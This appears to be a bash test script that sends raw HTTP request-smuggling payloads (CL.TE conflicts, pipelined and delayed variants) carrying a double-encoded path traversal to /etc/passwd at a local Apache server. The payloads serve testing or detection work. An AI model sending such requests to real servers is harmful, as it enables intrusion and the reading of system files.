#!/bin/bash
set -u
DIR=test_smuggle_all
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
REQ="$DIR/_req"

post_clte() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: %s\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT" "$1"; }
post_te_ka() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"; }
g11()  { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g10close() { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$1" "$PORT"; }

echo "== 1. Pipelined clean then smuggled =="
: > "$REQ"; g11 / >> "$REQ"; post_clte close >> "$REQ"
pipe_case a1_pipelined_clean_then_smuggled "$REQ"

echo "== 2. Smuggled then pipelined clean =="
: > "$REQ"; post_clte close >> "$REQ"; g10close / >> "$REQ"
pipe_case a2_smuggled_then_pipelined_clean "$REQ"

echo "== 3. Multi pipelined GETs hiding the malicious fetch =="
: > "$REQ"; g11 / >> "$REQ"; g11 /icons/ >> "$REQ"; post_clte close >> "$REQ"
pipe_case a3_multi_pipelined_gets_hidden_malicious_fetch "$REQ"

echo "== 5. Delayed pipelined smuggling =="
a5_stream() {
    g11 /
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
    sleep 1
    printf '0\r\n\r\n'
}
stream_case a5_delayed_pipelined_smuggling yes a5_stream

echo "== 6. Mixed benign/malicious response alignment (TE-only keeps the pipeline) =="
: > "$REQ"; g11 / >> "$REQ"; post_te_ka >> "$REQ"; g11 /icons/ >> "$REQ"
pipe_case a6_mixed_benign_malicious_response_alignment "$REQ"

rm -f "$REQ"
finish